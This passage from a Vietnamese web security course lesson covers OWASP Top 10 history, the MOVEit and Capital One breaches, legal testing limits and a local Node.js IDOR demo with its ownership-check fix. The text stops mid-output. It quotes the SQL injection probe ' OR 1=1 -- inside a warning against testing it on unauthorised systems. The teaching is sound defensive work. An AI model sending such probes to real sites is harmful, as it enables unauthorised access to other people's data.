  <div class="kv"><span class="k">SQL Injection (tiêm lệnh SQL)</span><span class="v">Bạn điền vào tờ khai ngân hàng một câu lệnh xen lẫn dữ liệu — “Tài khoản: admin; bỏ qua bước kiểm chữ ký phía dưới” — và nhân viên máy móc làm theo đúng câu chữ viết tay đó như mệnh lệnh chính thức.</span></div>
  <div class="kv"><span class="k">XSS (Cross-Site Scripting — chèn mã kịch bản chéo trang)</span><span class="v">Ai đó dán một tờ giấy hướng dẫn giả lên bảng thông báo chung của lớp. Bạn sinh viên khác đi ngang đọc tờ giấy đó và vô thức làm theo lệnh ẩn bên trong, đưa luôn thẻ sinh viên cho kẻ xấu.</span></div>
  <div class="kv"><span class="k">Lộ khoá bí mật (Leaked Secrets)</span><span class="v">Viết mã PIN thẻ ngân hàng lên giấy nhớ dán thẳng lên mặt thẻ, chụp ảnh gửi vào nhóm chat công khai — rồi tưởng xoá tin nhắn sau năm phút là mã PIN lại an toàn như cũ.</span></div>
</div>
<p>Nói gọn một câu: <strong>bảo mật web (web security)</strong> là kỹ năng kỹ thuật giúp giữ cho ứng dụng web, API và dữ liệu người dùng an toàn trước những hành vi <em>cố tình lợi dụng</em> — không chỉ trước lỗi vô tình. Kiểm thử chức năng hỏi: <em>“Tính năng có chạy đúng khi người dùng tử tế bấm đúng nút không?”</em>. Tư duy bảo mật hỏi: <em>“Chuyện gì xảy ra khi có người bỏ qua giao diện của mình, gửi dữ liệu cố ý làm sai định dạng, tự đổi mã ID trên URL, dùng lại token cũ, hoặc gọi thẳng API không theo trình tự?”</em></p>
<div class="lz-stack">
  <div class="lz-layer"><span class="lz-k">Tầng 1 · Trình duyệt &amp; Client</span><span class="lz-v">HTML, React/Next.js, cookie và các chính sách trình duyệt — <strong>CSP</strong> (luật giới hạn script nào được phép chạy, sẽ học ở Chương 2), <strong>SameSite</strong> (luật kiểm soát khi nào cookie được gửi giữa các trang, Chương 5) và <strong>CORS</strong> (luật quy định trang ngoài nào được đọc phản hồi API, Chương 5). Bảo vệ người dùng khỏi mã độc đánh cắp phiên, nhưng máy chủ KHÔNG BAO GIỜ được chỉ tin vào kiểm tra ở phía giao diện.</span></div>
  <div class="lz-layer"><span class="lz-k">Tầng 2 · Đường truyền &amp; Reverse Proxy</span><span class="lz-v">HTTPS/TLS mã hoá gói tin trên đường truyền; Nginx hoặc cổng vào chặn tốc độ gọi (rate limit), giới hạn kích thước request và gắn header bảo mật. Nó chống nghe lén trên Wi-Fi công cộng, nhưng KHÔNG sửa được lỗi logic trong code backend.</span></div>
  <div class="lz-layer"><span class="lz-k">Tầng 3 · Mã ứng dụng &amp; API</span><span class="lz-v">Express, Next.js Route Handlers hoặc Spring Boot controller. Đây là nơi phần lớn lỗ hổng nặng nhất xảy ra: kiểm quyền sở hữu, truy vấn tham số hoá, kiểm tra file tải lên và thu hồi phiên đăng nhập.</span></div>
  <div class="lz-layer"><span class="lz-k">Tầng 4 · Cơ sở dữ liệu, Tệp &amp; Bí mật</span><span class="lz-v">Tài khoản PostgreSQL quyền tối thiểu, mật khẩu băm có muối (bcrypt/argon2, Chương 4), lưu tệp an toàn trên R2/S3 (Chương 6) và giữ biến bí mật hoàn toàn bên ngoài Git cùng ảnh Docker (Chương 7).</span></div>
  <div class="lz-layer"><span class="lz-k">Tầng 5 · Nhật ký, Cảnh báo &amp; Sao lưu</span><span class="lz-v">Ghi log có cấu trúc (tuyệt đối không log mật khẩu hay token), phát hiện tăng đột biến mã lỗi 401/403, quy trình ứng phó sự cố và bản sao lưu ngoại tuyến để phát hiện sớm và khôi phục được (Chương 9).</span></div>
</div>
<p>Trước khi đi vào lỗ hổng thật, hãy nắm gọn hai bộ từ vựng nền mà hầu như cuộc trao đổi bảo mật hay buổi phỏng vấn nào cũng nhắc — ánh xạ thẳng lên ví dụ API đặt phòng lab (<code>GET /api/bookings/:id</code>) khi <code>an</code> thử đọc lén đơn <code>102</code> của <code>binh</code>:</p>
<ul>
  <li><strong>Bộ ba CIA (ba thuộc tính cần bảo vệ):</strong> <strong>Confidentiality (Tính bí mật)</strong> đảm bảo chỉ người có quyền mới đọc được dữ liệu (vỡ khi <code>an</code> đọc được đơn <code>102</code> riêng tư của <code>binh</code>); <strong>Integrity (Tính toàn vẹn)</strong> ngăn người không có quyền sửa hoặc xoá dữ liệu (vỡ nếu <code>an</code> sửa/huỷ được đơn của <code>binh</code>); <strong>Availability (Tính sẵn sàng)</strong> đảm bảo người dùng hợp lệ luôn truy cập được dịch vụ khi cần (vỡ khi kẻ tấn công đánh sập hoặc làm quá tải API).</li>
  <li><strong>Vulnerability (Lỗ hổng):</strong> điểm yếu trong code hoặc cấu hình — ở đây là API quên kiểm <code>booking.ownerId === userId</code>.</li>
  <li><strong>Threat (Mối đe doạ):</strong> tác nhân hoặc tình huống có thể lợi dụng điểm yếu đó — ở đây là một sinh viên khác đã đăng nhập hoặc script tự động quét lần lượt các mã ID.</li>
  <li><strong>Exploit (Khai thác):</strong> hành động hoặc payload cụ thể kích hoạt lỗ hổng — ở đây là <code>an</code> đổi <code>/api/bookings/101</code> thành <code>/api/bookings/102</code>.</li>
  <li><strong>Risk (Rủi ro):</strong> xác suất xảy ra × mức độ thiệt hại khi mối đe doạ khai thác lỗ hổng — ở đây là lộ ghi chú riêng tư, mã bí mật của sinh viên và vi phạm quy định bảo vệ dữ liệu.</li>
</ul>
<p>Hãy thử đặt ba câu hỏi <strong>“nếu… thì sao”</strong> cực kỳ sát đời sinh viên:</p>
<ul>
  <li><strong>Nếu</strong> nhóm làm đồ án SWP391 viết tuyến <code>GET /api/orders/:id</code>, đã kiểm tra người gọi có đăng nhập hay chưa nhưng quên kiểm đơn hàng đó có thuộc về họ không? Bất kỳ ai tạo một tài khoản miễn phí đều viết được vòng lặp 5 dòng chạy từ <code>id=1</code> tới <code>id=5000</code> để tải sạch đơn hàng, số điện thoại và địa chỉ của mọi khách trong vài giây.</li>
  <li><strong>Nếu</strong> bạn đặt tiền tố <code>NEXT_PUBLIC_</code> trước một khoá API dịch vụ trả phí trong Next.js để component frontend gọi cho tiện? Next.js sẽ đóng gói thẳng khoá đó vào file JavaScript công khai tải xuống trình duyệt của mọi người xem. Ai mở DevTools cũng chép được khoá và đốt sạch hạn mức hoặc tiền trong tài khoản của bạn.</li>
  <li><strong>Nếu</strong> người dùng nghi máy bị lộ nên vội đổi mật khẩu, nhưng backend lại quên kiểm xem <strong>JWT</strong> cũ (JSON Web Token — thẻ đăng nhập có chữ ký do máy chủ cấp, sẽ học kỹ ở Chương 4) có được cấp <em>trước</em> thời điểm đổi mật khẩu hay không? Kẻ cầm token cũ vẫn ung dung gọi API trong nhiều ngày, thậm chí cả tháng.</li>
</ul>

<h3>Vì sao lập trình viên nào cũng phải chịu trách nhiệm — và câu chuyện từ một dự án sinh viên thật</h3>
<p>Nhiều bạn mới học hay nghĩ bảo mật là việc của “đội an ninh mạng” hoặc của bức tường lửa (firewall) đứng trước máy chủ. Thực tế, tường lửa mạng không hiểu nghiệp vụ ứng dụng, và ngay cả khi <strong>WAF</strong> (Web Application Firewall — tường lửa ứng dụng web) hay reverse proxy giải mã TLS để đọc được toàn bộ nội dung request, nó cũng không biết bản ghi số <code>102</code> thuộc về ai. Một yêu cầu hợp lệ để xem đơn đặt phòng của chính mình và một yêu cầu đọc lén đơn của người khác có cấu trúc HTTP giống hệt nhau — chỉ có <strong>code ứng dụng do bạn viết</strong> mới biết bản ghi số <code>102</code> thuộc về ai.</p>
<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-0-8-bat-dau-tai-day-a2.webp" alt="Minh hoạ ranh giới tin cậy ngăn cách các yêu cầu chưa đáng tin từ trình duyệt và bot bên trái với máy chủ và cơ sở dữ liệu bên phải thông qua chốt kiểm soát hình khiên."></p>
<p>Thói quen đắt giá nhất trong bảo mật web là luôn vẽ một <strong>ranh giới tin cậy (trust boundary)</strong> trong đầu. Mọi thứ đi từ phía bên trái bức tường đó vào máy chủ — tham số URL, query string, JSON body, cookie, HTTP header, tên tệp, kiểu <code>Content-Type</code> — đều đến từ <strong>nguồn không đáng tin (untrusted)</strong>. Kẻ tấn công không cần bấm nút trên giao diện React của bạn; họ mở <code>curl</code>, DevTools hoặc chạy một đoạn script gửi thẳng bất kỳ dữ liệu nào tới API.</p>
<div class="note-ct"><strong>Sự cố bảo mật có thật từ một dự án sinh viên đang chạy production (trích sổ lỗi nội bộ, ẩn danh):</strong>
<ul>
  <li><strong>Sự cố A (15/11/2026 — đổi mật khẩu không đăng xuất được máy khác):</strong> Khi người dùng đổi hoặc đặt lại mật khẩu (hoặc quản trị viên đổi vai trò), backend đã tăng bộ đếm <code>roleVersion</code> trong cơ sở dữ liệu (<code>roleVersion</code> là số phiên bản quyền/phiên lưu cả trong CSDL lẫn trong mỗi JWT: mỗi khi đổi mật khẩu hay đổi vai trò thì số trong CSDL tăng lên, nên token cũ mang số cũ phải bị từ chối). Tuy nhiên, các lớp kiểm tra ở REST API (<code>authenticate</code>, chốt quyền admin và <code>refreshToken</code>) chỉ kiểm tài khoản có bị khoá hay không mà quên so <code>roleVersion</code> trong JWT với cơ sở dữ liệu. Hậu quả: máy khác — kể cả kẻ cầm token bị lộ — vẫn gọi API bình thường và gia hạn token mới tới 30 ngày sau khi chủ tài khoản đã đổi mật khẩu. <em>Cách sửa:</em> gắn hàm kiểm tra phiên hợp lệ trả <code>401 SESSION_REVOKED</code> vào cả 4 đường đi của request và refresh, thêm tuyến <code>POST /auth/logout-all</code>, kèm test trên cơ sở dữ liệu thật chứng minh token cũ chết ngay.</li>
  <li><strong>Sự cố B (14/11/2026 — upload URL ký sẵn tin nguyên kiểu tệp và key do client khai):</strong> Hai luồng tạo <strong>URL ký sẵn (presigned URL</strong> — đường dẫn tạm do server ký cho phép trình duyệt tải tệp thẳng lên kho lưu trữ đám mây R2 mà không đi vòng qua API) đã ký đúng kiểu <code>Content-Type</code> do client gửi lên — cho phép tải tệp nội dung chủ động (HTML, SVG, JavaScript) vào chung bucket media. Đồng thời, <strong>tuyến hoàn tất tải lên</strong> (<code>complete</code> — API mà frontend gọi ngay sau khi tải xong để báo server ghi nhận mã tệp/key vừa lưu) chỉ kiểm định dạng tên tệp mà không kiểm key có thuộc người gọi không, khiến một người dùng có thể <strong>đưa tệp của người khác vào hàng chờ dọn dẹp</strong> (danh sách chờ để tác vụ nền tự động xoá khi hết hạn). <em>Cách sửa:</em> hạ các kiểu nguy hiểm (HTML/SVG/JS/XML theo kiểu hoặc đuôi tệp) xuống <code>application/octet-stream</code> trước khi ký, kiểm quyền sở hữu key (<code>403 KEY_NOT_OWNED</code>) ở cả tuyến hoàn tất lẫn tác vụ dọn dẹp, và phủ kiểm thử phân quyền tự động.</li>
</ul>
<p>Điểm chung của cả hai sự cố trên: không có cái nào do tường lửa hỏng hay lỗ hổng nhân Linux. Cả hai đều là chi tiết logic bị bỏ sót trong code backend thường ngày — và đều được phát hiện, vá gọn nhờ đọc code có tư duy bảo mật kèm viết test.</p></div>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — “App em có HTTPS, đăng nhập JWT, và frontend React đã ẩn nút Xoá khỏi người dùng thường — vậy là an toàn rồi?”</strong> Cả ba thứ đó KHÔNG chặn được một API backend viết thiếu kiểm tra. HTTPS chỉ mã hoá đường truyền giữa client và máy chủ — request vẫn đi thẳng tới API của bạn (và ngay cả khi WAF giải mã để đọc nội dung, nó vẫn không biết bài viết <code>42</code> hay bản ghi <code>102</code> thuộc về ai — chỉ code ứng dụng biết). Một JWT hợp lệ chỉ chứng minh người gọi là ai (một tài khoản đã đăng nhập hợp lệ), không chứng minh họ sở hữu bản ghi đang gọi. Còn ẩn nút trên React chỉ đổi giao diện trên màn hình — ai cũng mở DevTools xem địa chỉ API rồi gửi thẳng <code>DELETE /api/posts/42</code> kèm token hợp lệ của mình. Mọi quyết định bảo mật đều phải kiểm ở phía máy chủ.</p></div>

<h3>OWASP và Top 10 ra đời thế nào — lịch sử và cách đọc đúng</h3>
<p>Cuối thập niên 1990 sang đầu những năm 2000, web chuyển từ các trang giới thiệu HTML tĩnh sang cửa hàng thương mại điện tử, cổng ngân hàng và diễn đàn tương tác. Doanh nghiệp mua những bức tường lửa mạng đắt tiền nhưng vẫn liên tục bị xâm nhập qua cổng 80 và 443, vì lỗ hổng nằm ngay trong code ứng dụng web. Lúc đó lập trình viên chưa có tên gọi chung cho từng loại lỗ hổng, còn tài liệu bảo mật phần lớn bị khoá trong báo cáo tư vấn đắt đỏ.</p>
<p>Năm <strong>2001</strong>, Mark Curphey khởi xướng <strong>OWASP</strong> — tên ban đầu là <em>Open Web Application Security Project</em> — như một cộng đồng mở xuất bản miễn phí tài liệu, công cụ và tiêu chuẩn bảo mật ứng dụng. Năm <strong>2004</strong>, OWASP được đăng ký thành tổ chức phi lợi nhuận 501(c)(3) tại Hoa Kỳ. Đến năm <strong>2023</strong>, tổ chức chính thức đổi phần mở rộng chữ W thành <strong>Open Worldwide Application Security Project</strong> để phản ánh thực tế rằng bảo mật ứng dụng hiện đại bao trùm cả API, ứng dụng di động, đám mây và AI chứ không chỉ trang web truyền thống.</p>
<p>Tài liệu nổi tiếng nhất của OWASP là <strong>OWASP Top 10</strong> — danh sách nâng cao nhận thức về 10 nhóm rủi ro bảo mật ứng dụng web nghiêm trọng nhất, được cập nhật định kỳ sau mỗi vài năm:</p>
<ul>
  <li><strong>2003 và 2004</strong> — những ấn bản đầu tiên đặt tên thống nhất toàn cầu cho các lỗi như Injection, Cross-Site Scripting (XSS), Broken Access Control và Broken Authentication.</li>
  <li><strong>2007, 2010 và 2013</strong> — được các doanh nghiệp, đơn vị kiểm toán và bộ tiêu chuẩn tuân thủ lấy làm mốc tham chiếu nền tảng cho ứng dụng web.</li>
  <li><strong>2017</strong> — bổ sung XML External Entities (XXE) và Insecure Deserialization; nhóm Injection vẫn giữ vị trí số 1.</li>
  <li><strong>2021</strong> — bản cập nhật lớn dựa trên dữ liệu thực tế: <strong>Broken Access Control (Phân quyền hỏng) nhảy từ hạng #5 lên hạng #1</strong>, XSS được gộp chung vào nhóm Injection (#3), Insecure Design (#4 — Thiết kế thiếu an toàn) nhấn mạnh sai sót từ khâu thiết kế, và <strong>SSRF</strong> (Server-Side Request Forgery — lừa máy chủ gọi hộ một địa chỉ nội bộ; sẽ học ở Chương 6) bước vào hạng #10 từ khảo sát cộng đồng.</li>
  <li><strong>2025 (bản mới nhất)</strong> — cập nhật theo rủi ro phần mềm hiện đại: <strong>Broken Access Control giữ vững #1</strong> và <strong>gộp luôn SSRF vào A01</strong> (SSRF không còn là mục A10 riêng); <strong>Security Misconfiguration (Cấu hình sai)</strong> tăng lên #2; <strong>Software Supply Chain Failures (Lỗi chuỗi cung ứng phần mềm)</strong> thành mục riêng ở #3 (mở rộng từ mục A06 cũ về thư viện lỗ hổng); và <strong>Mishandling of Exceptional Conditions (Xử lý sai tình huống ngoại lệ)</strong> trở thành mục #10 mới (bao quát lỗi fail-open, xử lý ngoại lệ thiếu an toàn). Song song với đó, OWASP còn phát hành <strong>OWASP API Security Top 10</strong> (các bản 2019 và 2023), trong đó lỗi phân quyền cấp đối tượng (BOLA/IDOR) đứng số 1.</li>
</ul>
<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Bước 1 · Dữ liệu + khảo sát</span><span class="lz-t">Thu thập bằng chứng thực tế</span><span class="lz-d">OWASP tổng hợp thống kê lỗ hổng ẩn danh từ các cuộc đánh giá thực tế của nhiều tổ chức, cộng khảo sát cộng đồng cho những lỗi máy quét tự động khó bắt (như SSRF).</span></div>
  <div class="lz-step"><span class="lz-k">Bước 2 · Ánh xạ về CWE</span><span class="lz-t">Gom nhóm nguyên nhân gốc</span><span class="lz-d">Mỗi báo cáo lỗi được ánh xạ về mã điểm yếu <strong>CWE</strong> (Common Weakness Enumeration của MITRE — danh mục chuẩn đánh số các nguyên nhân gốc của lỗ hổng phần mềm, ví dụ CWE-89 là SQL injection) để gom hàng trăm lỗi nhỏ thành các nhóm rủi ro rõ ràng.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 3 · Xếp hạng Top 10</span><span class="lz-t">Công bố danh sách nhận thức</span><span class="lz-d">Xếp hạng dựa trên mức độ phổ biến và khả năng khai thác/tác động. Đây là điểm khởi đầu để nâng cao nhận thức, không phải checklist duy nhất.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 4 · Áp vào code thật</span><span class="lz-t">Dùng Cheat Sheet &amp; ASVS</span><span class="lz-d">Lập trình viên kết hợp Top 10 với bộ OWASP Cheat Sheet Series và chuẩn <strong>ASVS</strong> (Application Security Verification Standard — bộ tiêu chuẩn kiểm chứng bảo mật ứng dụng gồm các yêu cầu cụ thể có thể kiểm thử được) để viết code phòng thủ và test.</span></div>
</div>
<p>Bản mới nhất hiện hành là <strong>OWASP Top 10:2025</strong>; bảng dưới đây dùng khung <strong>2021</strong> chỉ để ánh xạ gọn vào bố cục chương của khoá học này (kèm ghi chú thay đổi ở bản 2025):</p>
<table>
  <thead>
    <tr><th>OWASP Top 10 (ánh xạ khoá theo khung 2021)</th><th>Hiểu nôm na là gì</th><th>Học và thực hành ở đâu trong khoá</th></tr>
  </thead>
  <tbody>
    <tr><td><strong>A01 · Broken Access Control</strong> (Phân quyền hỏng)</td><td>Người dùng xem hoặc sửa dữ liệu, thao tác quản trị không thuộc quyền mình (giữ nguyên A01 ở bản 2025 và gộp thêm SSRF)</td><td>Chương 3 (IDOR, RBAC — phân quyền theo vai trò, gán hàng loạt, test quyền)</td></tr>
    <tr><td><strong>A02 · Cryptographic Failures</strong> (Lỗi mật mã)</td><td>Lưu mật khẩu yếu, thiếu HTTPS, để lộ bí mật hoặc dữ liệu nhạy cảm (A04 ở bản 2025)</td><td>Chương 4 (bcrypt/argon2) &amp; Chương 7 (bí mật)</td></tr>
    <tr><td><strong>A03 · Injection</strong> (Tiêm mã)</td><td>Dữ liệu đầu vào làm đổi lệnh SQL, NoSQL, lệnh hệ thống hoặc mã HTML/JS (XSS) (A05 ở bản 2025)</td><td>Chương 1 (SQL/NoSQL/Lệnh) &amp; Chương 2 (XSS)</td></tr>
    <tr><td><strong>A04 · Insecure Design</strong> (Thiết kế thiếu an toàn)</td><td>Thiếu lớp kiểm soát ngay từ bản thiết kế tính năng trước khi viết code (A06 ở bản 2025)</td><td>Bài 0.2 (Mô hình hoá mối đe doạ) &amp; Chương 10</td></tr>
    <tr><td><strong>A05 · Security Misconfiguration</strong> (Cấu hình sai)</td><td>Mở CORS quá rộng, thiếu header bảo mật, để lộ trang debug hay mật khẩu mặc định (tăng lên A02 ở bản 2025)</td><td>Chương 5 (CORS/header) &amp; Chương 7</td></tr>
    <tr><td><strong>A06 · Vulnerable &amp; Outdated Components</strong> (Thành phần có lỗ hổng)</td><td>Dùng thư viện cũ đã có CVE công khai hoặc cài nhầm gói npm độc hại (mở rộng thành A03:2025 Software Supply Chain Failures)</td><td>Chương 8 (npm audit, Dependabot, chuỗi cung ứng)</td></tr>
    <tr><td><strong>A07 · Identification &amp; Auth Failures</strong> (Lỗi nhận diện &amp; xác thực)</td><td>Không giới hạn dò mật khẩu, cookie/JWT kém an toàn, không thu hồi phiên (A07:2025 Authentication Failures)</td><td>Chương 4 (mật khẩu, phiên, JWT, MFA)</td></tr>
    <tr><td><strong>A08 · Software &amp; Data Integrity Failures</strong> (Lỗi toàn vẹn phần mềm/dữ liệu)</td><td>Deserialize nguy hiểm, cập nhật không kiểm chữ ký, pipeline CI hoặc gói bị sửa (giữ A08 ở bản 2025)</td><td>Chương 6 (phân tích dữ liệu) &amp; Chương 8 (lockfile/<strong>SBOM</strong> — bảng kê thành phần phần mềm liệt kê mọi thư viện ứng dụng dùng)</td></tr>
    <tr><td><strong>A09 · Security Logging &amp; Monitoring Failures</strong> (Lỗi log &amp; giám sát)</td><td>Không ghi nhận dấu hiệu bị đánh (hoặc log lộ mật khẩu), nhiều tháng sau mới biết (A09:2025 Security Logging &amp; Alerting Failures)</td><td>Chương 9 (log an toàn, phát hiện, ứng phó sự cố)</td></tr>
    <tr><td><strong>A10 (2021) · Server-Side Request Forgery (SSRF)</strong></td><td>Lừa máy chủ tự gọi vào mạng nội bộ hoặc địa chỉ metadata đám mây (<em>đã gộp vào A01 ở bản 2025 — không còn là A10</em>)</td><td>Chương 6 (SSRF &amp; danh sách trắng)</td></tr>
  </tbody>
</table>
<div class="callout warn"><strong>Lưu ý khi đi phỏng vấn (2021 so với 2025):</strong> Bảng trên dùng cách đánh số 2021 chỉ để ánh xạ theo bố cục các chương trong khoá. Bản chính thức mới nhất là <strong>OWASP Top 10:2025</strong> (<code>owasp.org/Top10/2025</code>): A01 Broken Access Control (đã gộp SSRF), A02 Security Misconfiguration, A03 Software Supply Chain Failures, A04 Cryptographic Failures, A05 Injection, A06 Insecure Design, A07 Authentication Failures, A08 Software or Data Integrity Failures, A09 Security Logging &amp; Alerting Failures, và A10 là nhóm mới <strong>Mishandling of Exceptional Conditions</strong> (xử lý sai tình huống ngoại lệ). Đừng trả lời «A10 là SSRF» như thông tin hiện hành.</div>

<h3>Góc kẻ xấu: những vụ tấn công web có thật (và cách phòng)</h3>
<p>Lỗ hổng web không phải bài toán trên giấy. Trên internet lúc nào cũng có bot tự động quét hàng triệu máy chủ mỗi phút để dò các lỗi quen thuộc. Hai sự cố đã được ghi nhận chính thức dưới đây cho thấy chỉ một sai sót ở tầng ứng dụng có thể gây hậu quả lớn tới mức nào:</p>
<ul>
  <li><strong>MOVEit Transfer (2023) — CVE-2023-34362 (nguồn: NVD, CISA):</strong> Ứng dụng web truyền tệp MOVEit Transfer của hãng Progress Software dính một lỗ hổng <strong>SQL injection</strong> mức độ nghiêm trọng. Nhóm mã độc tống tiền Cl0p đã khai thác hàng loạt trước khi nhiều nơi kịp vá, đánh cắp dữ liệu của hàng nghìn tổ chức trên toàn cầu. <em>Cách phòng:</em> tuyệt đối không nối chuỗi dữ liệu đầu vào vào câu SQL; luôn dùng truy vấn tham số hoá (parameterized queries) hoặc ORM đúng chuẩn và giới hạn quyền tài khoản CSDL. Bạn sẽ mổ xẻ và vá SQL injection tận gốc ở <a href="/courses/web-security/learn?lessonSlug=sec-1-1-sql">Bài 1.1</a>.</li>
  <li><strong>Capital One (2019) (nguồn: Bộ Tư pháp Hoa Kỳ — DOJ, công bố của Capital One):</strong> Cấu hình sai tường lửa ứng dụng web (WAF) tạo ra lỗ hổng <strong>SSRF (Server-Side Request Forgery — lừa máy chủ gọi hộ một địa chỉ nội bộ)</strong>, khiến máy chủ EC2 tự gọi vào <strong>địa chỉ siêu dữ liệu máy ảo AWS (instance metadata endpoint)</strong> tại <code>169.254.169.254</code> — một địa chỉ nội bộ chỉ máy ảo trên cloud mới gọi được để lấy cấu hình và khoá tạm của chính mình — rồi trả về khoá truy cập tạm <strong>IAM</strong> (Identity and Access Management — hệ thống quản lý danh tính và quyền truy cập trên AWS). Kẻ tấn công dùng khoá đó sao chép hồ sơ của hơn 100 triệu khách hàng và người nộp đơn thẻ tín dụng từ kho lưu trữ S3. <em>Cách phòng:</em> không để người dùng tự do quyết định URL mà server sẽ fetch, dùng danh sách trắng (allowlist), cấp quyền IAM tối thiểu và bật IMDSv2 (giao thức metadata tăng cứng có yêu cầu token phiên của AWS, sẽ học ở Chương 6). Bạn sẽ thực hành phòng chống SSRF ở <a href="/courses/web-security/learn?lessonSlug=sec-6-1-ssrf">Bài 6.1</a>.</li>
</ul>
<p>Sang <a href="/courses/web-security/learn?lessonSlug=sec-0-9-bat-dau-khi-khong-co">Bắt đầu tại đây (2/2)</a>, chúng ta sẽ phân tích thêm vụ Equifax (2017 — CVE-2017-5638) và câu chuyện thật về những khoá API bị bot quét sạch chỉ vài phút sau khi lỡ đẩy lên GitHub công khai.</p>

<h3>Đạo đức và ranh giới pháp lý: chỉ thử trên hệ thống của chính mình</h3>
<p>Trước khi chạy dòng lệnh thực hành đầu tiên trong khoá, hãy nhớ kỹ nguyên tắc bất di bất dịch này: <strong>bạn CHỈ được phép thử nghiệm khai thác lỗ hổng trên hệ thống của chính mình ở máy cục bộ (<code>127.0.0.1</code> / <code>localhost</code>), trên các nền tảng luyện tập được phép, hoặc trên hệ thống có văn bản uỷ quyền rõ ràng.</strong></p>
<p>Kiểm thử bảo mật chỉ hợp pháp trong bốn ngữ cảnh sau:</p>
<ol>
  <li><strong>Môi trường cục bộ của chính bạn:</strong> các script demo, container Docker trên máy bạn (như OWASP Juice Shop ở Bài 0.1) hoặc máy chủ cá nhân bạn tự làm chủ.</li>
  <li><strong>Nền tảng luyện tập và CTF được phép:</strong> các phòng lab cố ý có lỗ hổng hoặc giải đấu CTF do chính nhà cung cấp dựng ra mời thử (như PortSwigger Web Security Academy hay Hack The Box), trong đúng phạm vi và phiên lab họ nêu.</li>
  <li><strong>Chương trình Bug Bounty chính thức:</strong> kiểm thử đúng trong phạm vi (scope) và quy định mà công ty công bố công khai.</li>
  <li><strong>Hợp đồng kiểm thử xâm nhập (pentest) có ký kết:</strong> có văn bản uỷ quyền rõ dải IP/tên miền mục tiêu, khung thời gian và đầu mối liên hệ khẩn cấp.</li>
</ol>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — “Em chỉ thử gõ <code>' OR 1=1 --</code> vào cổng sinh viên của trường hoặc một shop bán hàng để xem họ có lỗi không thôi, em đâu có lấy dữ liệu — chắc không sao?”</strong> Thử dò hay gửi payload khai thác lên hệ thống không có uỷ quyền là hành vi vi phạm pháp luật ở hầu hết các quốc gia (tại Việt Nam có Luật An ninh mạng và các điều khoản Bộ luật Hình sự về xâm nhập trái phép mạng máy tính; ở Mỹ có đạo luật CFAA). Mọi yêu cầu gửi đi đều để lại địa chỉ IP và tài khoản trong nhật ký máy chủ, chưa kể một payload thử vô tình có thể làm hỏng dữ liệu thật hoặc kích hoạt khoá tài khoản. Khoá học này rèn bạn kỹ năng <em>xây và vá</em>; mọi bài thử phá chỉ chạy trong phạm vi <code>127.0.0.1</code>.</p></div>

<h3>Chạy thử từng bước: thấy tận mắt 2 lỗ hổng, vá ngay và viết test khoá chặt</h3>
<p>Lý thuyết chỉ thật sự thấm khi bạn tự nhìn thấy lỗ hổng xảy ra rồi thấy bản vá chặn đứng nó ngay trên màn hình của mình. Cả ba script dưới đây đều chạy bằng <strong>Node.js 22.13+ (khuyến nghị bản LTS mới nhất)</strong> trên Mac, Windows hay Linux, <strong>không cần cài bất kỳ gói ngoài nào</strong> (không cần <code>npm install</code>), chạy hoàn toàn cục bộ trên máy bạn. (Lưu ý: nếu máy bạn đang ở Node.js 22.5–22.12, Demo 2 cần chạy thêm cờ <code>node --experimental-sqlite 02-sqli-xem-truoc.mjs</code>; từ 22.13 trở lên không cần cờ, và dòng cảnh báo <code>ExperimentalWarning</code> về SQLite in ra stderr là hoàn toàn bình thường.)</p>

<h4>Bước 1 — Nhìn tận mắt lỗi số 1 của OWASP (Phân quyền hỏng / IDOR) và vá bằng 3 dòng</h4>
<p>Lưu đoạn mã sau thành tệp <code>01-idor-nhin-len.mjs</code> rồi chạy lệnh <code>node 01-idor-nhin-len.mjs</code>. Script dùng sẵn đối tượng chuẩn web <code>Request</code> và <code>Response</code> tích hợp trong Node 22.13+ (cùng mô hình với Next.js Route Handlers) để mô phỏng API đặt phòng lab. Sinh viên <code>an</code> đã đăng nhập hợp lệ, gọi xem đơn <code>101</code> (của mình), rồi đổi số trên URL thành <code>102</code> (đơn riêng của <code>binh</code>):</p>
<pre><code class="language-javascript"><span class="tok-comment">// Demo 1: Phân quyền hỏng (IDOR) — nhìn thấy cục bộ, rồi vá ngay.</span>
<span class="tok-comment">// Dùng Request/Response chuẩn web có sẵn trong Node 22.13+ (giống Next.js Route Handlers).</span>

const bookings = new Map([
  ['101', { id: '101', ownerId: 'an', room: 'Lab 302', note: 'SWP391 demo rehearsal' }],
  ['102', { id: '102', ownerId: 'binh', room: 'Lab 405', note: 'Private thesis defense prep (secret code: 8842)' }],
]);

export function handleBookingRequest(req, { checkOwner }) {
  const userId = req.headers.get('x-user-id');
  if (!userId) {
    return Response.json({ error: 'UNAUTHENTICATED' }, { status: 401 });
  }

  const url = new URL(req.url);
  const match = url.pathname.match(/^&#92;/api&#92;/bookings&#92;/(&#92;d+)$/);
  if (!match) {
    return Response.json({ error: 'NOT_FOUND' }, { status: 404 });
  }

  const booking = bookings.get(match[1]);
  if (!booking) {
    return Response.json({ error: 'NOT_FOUND' }, { status: 404 });
  }

  <span class="tok-comment">// 3 dòng kiểm chủ sở hữu bị thiếu khiến API đã đăng nhập vẫn dính IDOR:</span>
  if (checkOwner &amp;&amp; booking.ownerId !== userId) {
    return Response.json({ error: 'FORBIDDEN_NOT_OWNER' }, { status: 403 });
  }

  return Response.json(booking, { status: 200 });
}

async function runScenario(label, checkOwner) {
  console.log(&#96;=== &#36;{label} ===&#96;);
  for (const id of ['101', '102']) {
    const req = new Request(&#96;http://127.0.0.1:18501/api/bookings/&#36;{id}&#96;, {
      headers: { 'x-user-id': 'an' },
    });
    const res = handleBookingRequest(req, { checkOwner });
    console.log(&#96;an -&gt; GET /api/bookings/&#36;{id} =&gt; &#36;{res.status} &#36;{await res.text()}&#96;);
  }
}

await runScenario('BEFORE FIX (missing ownership check)', false);
await runScenario('AFTER FIX (ownership check enforced)', true);</code></pre>
<div class="out">=== BEFORE FIX (missing ownership check) ===
an -&gt; GET /api/bookings/101 =&gt; 200 {"id":"101","ownerId":"an","room":"Lab 302","note":"SWP391 demo rehearsal"}
an -&gt; GET /api/bookings/102 =&gt; 200 {"id":"102","ownerId":"binh","room":"Lab 405","note":"Private thesis defense prep (secret code: 8842)"}
=== AFTER FIX (ownership check enforced) ===
